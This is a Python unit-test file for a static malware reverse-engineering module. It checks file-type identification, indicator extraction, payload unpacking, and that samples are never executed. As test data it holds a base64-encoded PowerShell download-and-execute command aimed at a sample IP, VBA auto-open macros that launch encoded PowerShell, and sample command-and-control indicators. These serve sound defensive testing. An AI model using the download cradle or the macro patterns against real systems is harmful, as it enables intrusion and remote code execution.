#!/usr/bin/env python3
"""Tests for gnoc_re.py - static reverse engineering: it must SAY things and EXECUTE nothing.

The canary tests are the point: a sample that would leave a file behind if it ran must leave no file,
and the IOC list must be quoted data, never something the module dialled.
"""
import base64
import hashlib
import json
import os
import shutil
import struct
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gnoc_re as R  # noqa: E402


def _have(*mods):
    """The reverse-engineering lab's packages are optional (requirements.txt lists none of them): without one the
    code says so in a note, and a test of what it finds has nothing to check."""
    import importlib.util
    return all(importlib.util.find_spec(m) for m in mods)


def _ws():
    d = tempfile.mkdtemp(prefix="gnoc-re-")
    os.makedirs(os.path.join(d, "the workspace"), exist_ok=True)
    return os.path.join(d, "the workspace")


def _pe_bytes(entry=0x1000, machine=0x8664, section=b".text"):
    """A minimal but well-formed PE file: DOS stub, PE signature, COFF + optional header, one section."""
    e_lfanew = 0x40
    dos = bytearray(b"MZ" + b"\x00" * 0x3A + struct.pack("<I", e_lfanew))
    coff = struct.pack("<HHIIIHH", machine, 1, 0x5F000000, 0, 0, 0xF0, 0x0022)
    opt = bytearray(0xF0)
    struct.pack_into("<H", opt, 0, 0x20B)          # PE32+
    struct.pack_into("<I", opt, 16, entry)         # AddressOfEntryPoint
    struct.pack_into("<Q", opt, 24, 0x140000000)   # ImageBase
    struct.pack_into("<I", opt, 32, 0x1000)        # SectionAlignment
    struct.pack_into("<I", opt, 36, 0x200)         # FileAlignment
    struct.pack_into("<H", opt, 68, 3)             # Subsystem: console
    struct.pack_into("<I", opt, 56, 0x2000)        # SizeOfImage
    struct.pack_into("<I", opt, 60, 0x200)         # SizeOfHeaders
    struct.pack_into("<I", opt, 108, 16)           # NumberOfRvaAndSizes
    sec = bytearray(40)
    sec[0:8] = section.ljust(8, b"\x00")
    struct.pack_into("<I", sec, 8, 0x1000)         # VirtualSize
    struct.pack_into("<I", sec, 12, 0x1000)        # VirtualAddress
    struct.pack_into("<I", sec, 16, 0x200)         # SizeOfRawData
    struct.pack_into("<I", sec, 20, 0x200)         # PointerToRawData
    struct.pack_into("<I", sec, 36, 0x60000020)    # Characteristics: code|execute|read
    head = bytes(dos) + b"PE\x00\x00" + coff + bytes(opt) + bytes(sec)
    head += b"\x00" * max(0, 0x200 - len(head))
    body = b"\x90" * 0x200                          # nops, so the entry disassembles to something
    return head + body


class Identify(unittest.TestCase):
    def setUp(self):
        self.ws = _ws()

    def tearDown(self):
        shutil.rmtree(os.path.dirname(self.ws), ignore_errors=True)

    def test_hashes_and_kind_of_text_and_elf(self):
        p = os.path.join(self.ws, "a.txt")
        with open(p, "wb") as fh:
            fh.write(b"hello endpoint hunter\n")
        got = R.identify(p)
        self.assertEqual(got["kind"], "text")
        self.assertEqual(got["sha256"], hashlib.sha256(b"hello endpoint hunter\n").hexdigest())
        self.assertEqual(got["md5"], hashlib.md5(b"hello endpoint hunter\n").hexdigest())
        self.assertEqual(got["size"], 22)

    def test_a_real_elf_is_read_without_running_it(self):
        if not os.path.exists("/usr/bin/ls"):
            self.skipTest("no /usr/bin/ls")
        res = R.analyze("/usr/bin/ls", disasm=False)
        self.assertEqual(res["identify"]["kind"], "elf")
        e = res["detail"]["elf"]
        self.assertEqual(e["class"], "elf64")
        self.assertEqual(e["machine"], "x86-64")
        self.assertTrue(e["entry"].startswith("0x"))
        self.assertTrue(e["needed"] or e["packed_hints"], "a dynamic ELF names its libraries")


class Pe(unittest.TestCase):
    @unittest.skipUnless(_have("pefile"), "needs pefile")
    def test_headers_sections_and_entry_parse(self):
        data = _pe_bytes()
        got = R.pe(data)
        self.assertIn(got["machine"], ("x86-64", "0x8664"))
        self.assertTrue(got["sections"], "a section table must parse")
        self.assertEqual(got["sections"][0]["name"], ".text")
        self.assertEqual(got["entry_rva"], 0x1000)

    def test_identify_says_pe_and_imphash_is_best_effort(self):
        p = os.path.join(tempfile.mkdtemp(prefix="gnoc-re-pe-"), "x.exe")
        with open(p, "wb") as fh:
            fh.write(_pe_bytes())
        got = R.identify(p)
        self.assertEqual(got["kind"], "pe")
        self.assertEqual(got["size"], 0x400)
        shutil.rmtree(os.path.dirname(p), ignore_errors=True)


class NeverExecutes(unittest.TestCase):
    """A sample that would leave a canary behind if it ran must leave no canary behind."""

    def setUp(self):
        self.ws = _ws()
        self.canary = os.path.join(self.ws, "CANARY")

    def tearDown(self):
        shutil.rmtree(os.path.dirname(self.ws), ignore_errors=True)

    def test_a_shell_script_is_analysed_not_run(self):
        p = os.path.join(self.ws, "drop.sh")
        with open(p, "w", encoding="utf-8") as fh:
            fh.write("#!/bin/sh\ntouch " + self.canary + "\n")
        os.chmod(p, 0o755)
        res = R.analyze(p, disasm=False)
        self.assertEqual(res["identify"]["kind"], "script")
        self.assertFalse(os.path.exists(self.canary), "the sample was executed")

    def test_a_python_sample_is_not_imported_or_run(self):
        p = os.path.join(self.ws, "drop.py")
        with open(p, "w", encoding="utf-8") as fh:
            fh.write("open(" + repr(self.canary) + ", 'w').write('pwned')\n")
        R.analyze(p, disasm=False)
        self.assertFalse(os.path.exists(self.canary), "the sample was imported or executed")

    def test_only_readonly_tools_may_touch_a_sample(self):
        """Prove it by watching the processes: every command run must be one of the read-only tools."""
        self.assertEqual(set(R._READONLY_TOOLS), {"file", "readelf", "objdump", "strings"})
        seen = []
        real = R.subprocess.run

        def spy(cmd, *a, **kw):
            seen.append(list(cmd) if isinstance(cmd, (list, tuple)) else [cmd])
            return real(cmd, *a, **kw)

        p = os.path.join(self.ws, "x.bin")
        with open(p, "wb") as fh:
            fh.write(b"MZ" + b"\x00" * 200 + b"hello")
        R.subprocess.run = spy
        try:
            R.analyze(p, disasm=False)
        finally:
            R.subprocess.run = real
        for cmd in seen:
            name = os.path.basename(str(cmd[0]))
            name = os.path.splitext(name)[0].lower() if os.name == "nt" else name   # file.EXE
            self.assertIn(name, R._READONLY_TOOLS, cmd)
        src = open(os.path.join(HERE, "gnoc_re.py"), encoding="utf-8").read()
        self.assertNotIn("import socket", src, "an IOC must never be contacted")
        self.assertNotIn("os.system(", src)
        self.assertNotIn("subprocess.Popen(", src)
        self.assertNotIn("shell=True", src)


class StringsAndIocs(unittest.TestCase):
    TEXT = ("beacon https://c2.evil-host.com/gate.php?id=1 and 45.77.12.9 and admin@evil-host.com "
            "wallet bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq key HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
            "mutex Global\\MUTEX_9f3a User-Agent Mozilla/5.0 (Windows NT 10.0; Win64; x64)")

    def test_strings_ascii_and_utf16(self):
        data = b"normal string here\x00" + "загрузка".encode("utf-16-le") + b"\x00\x00"
        got = [s for _, s in R.strings_of(data)]
        self.assertIn("normal string here", got)
        self.assertTrue(any("загрузка" in s for s in got), got)

    def test_iocs_find_every_shape(self):
        i = R.iocs(self.TEXT)
        self.assertIn("https://c2.evil-host.com/gate.php?id=1", i["urls"])
        self.assertIn("45.77.12.9", i["ips"])
        self.assertIn("admin@evil-host.com", i["emails"])
        self.assertTrue(any(w.startswith("bc1q") for w in i["btc"]), i["btc"])
        self.assertTrue(any("CurrentVersion" in r for r in i["registry"]), i["registry"])
        self.assertIn("Global\\MUTEX_9f3a", i["mutexes"])
        self.assertTrue(i["user_agents"])

    def test_capabilities_name_the_evidence(self):
        caps = R.capabilities([{"dll": "kernel32.dll", "functions": ["VirtualAlloc", "WriteProcessMemory",
                                                                   "CreateRemoteThread", "WinExec"]}],
                              "schtasks /create /tn updater")
        names = [c["behaviour"] for c in caps]
        self.assertIn("defence-evasion", names)
        self.assertIn("execution", names)
        self.assertIn("persistence", names)
        ev = next(c for c in caps if c["behaviour"] == "defence-evasion")["evidence"]
        self.assertIn("VirtualAlloc", ev)


class Unpack(unittest.TestCase):
    def test_powershell_encoded_command(self):
        payload = "IEX (New-Object Net.WebClient).DownloadString('http://45.77.12.9/a.ps1')"
        enc = base64.b64encode(payload.encode("utf-16-le")).decode()
        layers = R.unpack("powershell -NoP -W Hidden -enc " + enc)
        self.assertEqual(len(layers), 1)
        self.assertIn("DownloadString", layers[0]["text"])
        self.assertIn("http://45.77.12.9/a.ps1", layers[0]["text"])

    def test_nested_base64_peels_two_layers(self):
        once = base64.b64encode(b"write the beacon config to disk").decode()
        twice = base64.b64encode(once.encode()).decode()
        layers = R.unpack("blob = '" + twice + "'")
        self.assertGreaterEqual(len(layers), 1)
        self.assertIn("beacon", layers[-1]["text"])

    def test_js_packer_is_rebuilt_not_evaluated(self):
        packed = "eval(function(p,a,c,k,e,d){return p}('0 1 2',3,3,'alpha|beta|gamma'.split('|'),0,{}))"
        layers = R.unpack(packed)
        self.assertEqual(len(layers), 1)
        self.assertEqual(layers[0]["text"], "alpha beta gamma")
        self.assertEqual(R.unpack_js(packed), "alpha beta gamma")

    def test_indicators_inside_the_decoded_layer_count(self):
        payload = "http://198.51.100.7/payload.bin"
        enc = base64.b64encode(payload.encode("utf-16-le")).decode()
        d = tempfile.mkdtemp(prefix="gnoc-re-unpack-")
        try:
            p = os.path.join(d, "s.txt")
            with open(p, "w", encoding="utf-8") as fh:
                fh.write("powershell -enc " + enc + "\n")
            res = R.analyze(p, disasm=False)
            self.assertIn("http://198.51.100.7/payload.bin", res["detail"]["iocs"]["urls"])
            self.assertTrue(res["detail"]["unpacked"])
        finally:
            shutil.rmtree(d, ignore_errors=True)


class IdentifyEdges(unittest.TestCase):
    def test_a_class_file_is_java_not_data(self):
        # magic only: the constant pool is parsed elsewhere, this is what kind= says
        blob = b"\xca\xfe\xba\xbe" + b"\x00\x00\x00\x45" + b"\x00" * 40
        d = tempfile.mkdtemp(prefix="gnoc-re-id-")
        try:
            p = os.path.join(d, "A.class")
            with open(p, "wb") as fh:
                fh.write(blob)
            self.assertEqual(R.identify(p)["kind"], "java")
            fat = b"\xca\xfe\xba\xbe" + b"\x00\x00\x00\x02" + b"\x00" * 40   # nfat_arch = 2
            p2 = os.path.join(d, "fat.bin")
            with open(p2, "wb") as fh:
                fh.write(fat)
            self.assertEqual(R.identify(p2)["kind"], "machofat")
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def test_a_docm_is_not_reported_as_a_jar(self):
        import zipfile
        d = tempfile.mkdtemp(prefix="gnoc-re-docm2-")
        try:
            p = os.path.join(d, "m.docm")
            with zipfile.ZipFile(p, "w") as z:
                z.writestr("word/document.xml", "<doc/>")
                z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0" + b"\x00" * 32)
            with open(p, "rb") as fh:
                self.assertEqual(R.java(fh.read())["kind"], "zip")
            res = R.analyze(p, disasm=False)
            self.assertNotIn("java", res["detail"], "a docm is a zip, not a java archive")
            self.assertIn("vba", res["detail"])
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def test_a_plain_jar_gets_no_vba_section(self):
        import zipfile
        d = tempfile.mkdtemp(prefix="gnoc-re-jar-")
        try:
            p = os.path.join(d, "app.jar")
            with zipfile.ZipFile(p, "w") as z:
                z.writestr("com/x/A.class", b"\xca\xfe\xba\xbe" + b"\x00" * 8)
                z.writestr("META-INF/MANIFEST.MF", "Manifest-Version: 1.0\n")
            res = R.analyze(p, disasm=False)
            self.assertNotIn("vba", res["detail"], "a jar is not a macro container")
            self.assertEqual(res["detail"]["java"]["kind"], "jar")
        finally:
            shutil.rmtree(d, ignore_errors=True)


class DotNet(unittest.TestCase):
    def _managed(self, names):
        blob = b"".join(b"\x00" + n.encode() for n in names) + b"\x00"
        ver = b"v4.0.30319\x00"
        ver += b"\x00" * (-len(ver) % 4)

        def hdr(name, off, size):
            nb = name.encode() + b"\x00"
            nb += b"\x00" * (-len(nb) % 4)
            return struct.pack("<II", off, size) + nb

        base = 4 + 4 + 4 + 4 + len(ver) + 4
        strings_off = base + len(hdr("#Strings", 0, 0))
        root = (b"BSJB" + struct.pack("<HH", 1, 1) + b"\x00" * 4
                + struct.pack("<I", len(ver)) + ver + struct.pack("<HH", 0, 1)
                + hdr("#Strings", strings_off, len(blob)) + blob)
        return b"MZ" + b"\x00" * 0x30 + root

    def test_managed_assembly_names_are_read(self):
        got = R.dotnet(self._managed(["System.IO", "File", "DownloadString", "FromBase64String"]))
        self.assertTrue(got["managed"])
        for want in ("DownloadString", "FromBase64String", "System.IO"):
            self.assertIn(want, got["names"])
        self.assertIn("clr", got["runtime"])

    def test_a_plain_binary_is_not_managed(self):
        self.assertFalse(R.dotnet(b"MZ" + b"\x00" * 300)["managed"])


class Java(unittest.TestCase):
    def test_a_real_class_lists_classes_methods_and_constants(self):
        if not shutil.which("javac") or not shutil.which("java"):
            self.skipTest("no javac on PATH")
        d = tempfile.mkdtemp(prefix="gnoc-re-java-")
        try:
            src = os.path.join(d, "Evil.java")
            with open(src, "w", encoding="utf-8") as fh:
                fh.write('public class Evil { public static void main(String[] a) {'
                         ' System.out.println("http://198.51.100.4/x"); } }')
            import subprocess
            subprocess.run(["javac", src], cwd=d, capture_output=True, timeout=120)  # noqa: S603
            cls = os.path.join(d, "Evil.class")
            if not os.path.exists(cls):
                self.skipTest("javac produced nothing")
            with open(cls, "rb") as fh:
                got = R.java(fh.read(), cls)
            self.assertEqual(got["kind"], "class")
            self.assertIn("Evil", got["class_names"])
            self.assertIn("main", got["methods"])
            self.assertIn("http://198.51.100.4/x", got["strings"])
            res = R.analyze(cls, disasm=False)
            self.assertIn("http://198.51.100.4/x", res["detail"]["iocs"]["urls"])
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def test_not_java_is_said_so(self):
        self.assertEqual(R.java(b"hello")["kind"], "not-java")


class Vba(unittest.TestCase):
    class FakeOle:
        def __init__(self, streams):
            self.streams = streams

        def listdir(self):
            return [k.split("/") for k in self.streams]

        def openstream(self, entry):
            import io as _io
            return _io.BytesIO(self.streams["/".join(entry)])

        def close(self):
            pass

    def test_ovba_raw_chunks_roundtrip(self):
        plain = b"this is the project dir stream, plain and long enough to matter"
        i = 0
        out = bytearray(b"\x01")
        while i < len(plain):
            part = plain[i:i + 100]
            out += struct.pack("<H", len(part)) + part
            i += 100
        self.assertEqual(R._ovba_decompress(bytes(out)), plain)

    def test_ovba_copies_a_repeated_run(self):
        # flag 0b00010000: four raw bytes then one 2-byte copy token (diff 4, length 4)
        token = (4 << 12) | (4 - 3)
        payload = b"A" + b"B" + b"C" + b"D" + struct.pack("<H", token)
        # the chunk size counts the flag byte and every data byte that follows it
        stream = b"\x01" + struct.pack("<H", 0x8000 | (1 + len(payload))) + b"\x10" + payload
        self.assertEqual(R._ovba_decompress(stream), b"ABCDABCD")

    def test_macro_modules_and_dangerous_calls(self):
        streams = {
            "VBA/Module1": b'Sub AutoOpen()\r\nCreateObject("WScript.Shell").Run "powershell -enc AAAA"\r\nEnd Sub',
            "VBA/dir": b"\x01" + struct.pack("<H", 40) + b"AutoOpen Shell CreateObject" + b"\x00" * 12,
        }
        got = R.vba(b"\xd0\xcf\x11\xe0" + b"\x00" * 100, open_ole=lambda _b: self.FakeOle(streams))
        self.assertEqual(got["modules"][0]["name"], "Module1")
        self.assertIn("AutoOpen", got["suspicious"])
        self.assertIn("Shell", got["suspicious"])

    def test_a_macro_enabled_office_zip_is_opened(self):
        import zipfile
        d = tempfile.mkdtemp(prefix="gnoc-re-docm-")
        try:
            p = os.path.join(d, "invoice.docm")
            streams = {"VBA/Module1": b'Sub Workbook_Open()\r\nShell "calc"\r\nEnd Sub'}
            with zipfile.ZipFile(p, "w") as z:
                z.writestr("word/document.xml", "<doc/>")
                z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0" + b"\x00" * 64)
            with open(p, "rb") as fh:
                got = R.vba(fh.read(), open_ole=lambda _b: self.FakeOle(streams))
            self.assertEqual(got["kind"], "ooxml")
            self.assertEqual(got["source_entry"], "word/vbaProject.bin")
            self.assertIn("Workbook_Open", got["suspicious"])
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def test_a_plain_zip_has_no_macros(self):
        import zipfile
        d = tempfile.mkdtemp(prefix="gnoc-re-zip-")
        try:
            p = os.path.join(d, "x.zip")
            with zipfile.ZipFile(p, "w") as z:
                z.writestr("readme.txt", "hi")
            with open(p, "rb") as fh:
                got = R.vba(fh.read())
            self.assertIn("no vbaProject.bin", got["note"])
        finally:
            shutil.rmtree(d, ignore_errors=True)


class EmulationHook(unittest.TestCase):
    @unittest.skipUnless(_have("elftools", "unicorn"), "needs elftools, unicorn")
    def test_analyze_can_emulate_an_elf_entry(self):
        try:
            with open("/usr/bin/true", "rb") as fh:
                elf = fh.read(4) == b"\x7fELF"
        except OSError:
            elf = False
        if not elf:
            self.skipTest("no ELF /usr/bin/true here")
        res = R.analyze("/usr/bin/true", disasm=False, dynamic=True)
        em = res["detail"].get("emulation") or {}
        self.assertTrue(em.get("ok"), em)
        self.assertGreater(em["insns"], 0)
        self.assertTrue(em.get("stop"))


class Report(unittest.TestCase):
    def test_report_names_the_hash_and_the_no_execution_rule(self):
        d = tempfile.mkdtemp(prefix="gnoc-re-report-")
        try:
            p = os.path.join(d, "sample.txt")
            with open(p, "w", encoding="utf-8") as fh:
                fh.write("schtasks /create\nVirtualAlloc\n")
            out = os.path.join(d, "out")
            res = R.analyze(p, out_dir=out, disasm=False)
            self.assertTrue(os.path.isfile(res["report"]))
            text = open(res["report"], encoding="utf-8").read()
            self.assertIn(res["identify"]["sha256"], text)
            self.assertIn("never executed", text)
            self.assertIn("persistence", text)
            self.assertTrue(os.path.isfile(os.path.join(os.path.dirname(res["report"]), "analysis.json")))
            json.loads(open(os.path.join(os.path.dirname(res["report"]), "analysis.json"), encoding="utf-8").read())
        finally:
            shutil.rmtree(d, ignore_errors=True)

    @unittest.skipUnless(_have("yara"), "needs yara")
    def test_yara_matches_when_rules_are_given(self):
        d = tempfile.mkdtemp(prefix="gnoc-re-yara-")
        try:
            p = os.path.join(d, "s.txt")
            with open(p, "w", encoding="utf-8") as fh:
                fh.write("this sample says evil things\n")
            res = R.analyze(p, yara_rules='rule hit { strings: $a = "evil things" condition: $a }', disasm=False)
            self.assertTrue(res["detail"]["yara"]["ran"], res["detail"]["yara"])
            self.assertIn("hit", res["detail"]["yara"]["matches"])
        finally:
            shutil.rmtree(d, ignore_errors=True)

    def test_missing_sample_is_a_clean_error(self):
        with self.assertRaises(FileNotFoundError):
            R.read("/nonexistent/sample.bin")


if __name__ == "__main__":
    unittest.main(verbosity=2)
